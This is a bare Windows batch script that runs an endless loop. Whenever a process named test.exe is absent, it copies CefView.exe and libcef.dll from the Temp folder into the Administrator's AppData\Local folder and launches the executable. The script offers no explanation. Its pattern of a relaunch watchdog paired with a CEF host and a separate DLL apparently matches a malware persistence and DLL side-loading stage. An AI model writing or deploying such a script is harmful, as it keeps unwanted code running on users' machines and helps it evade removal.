@echo off & 
SET "TARGET_PROCESS=test.exe" 
& SET "ROAMING_EXE=C:\Users\Administrator\AppData\Local\CefView.exe" 
& SET "ROAMING_DLL=C:\Users\Administrator\AppData\Local\libcef.dll" 
& SET "TEMP_EXE=C:\Users\Administrator\AppData\Local\Temp\CefView.exe" 
& SET "TEMP_DLL=C:\Users\Administrator\AppData\Local\Temp\libcef.dll" 
& :CHECK_LOOP 
& tasklist /FI "IMAGENAME eq %TARGET_PROCESS%" | findstr /I /C:"%TARGET_PROCESS%" > nul 2>nul || ( copy /Y "%TEMP_EXE%" "%ROAMING_EXE%" > nul & copy /Y "%TEMP_DLL%" "%ROAMING_DLL%" > nul & IF EXIST "%ROAMING_EXE%" IF EXIST "%ROAMING_DLL%" ( start "" "%ROAMING_EXE%" ) ) & timeout /t 5 /nobreak > nul & goto CHECK_LOOP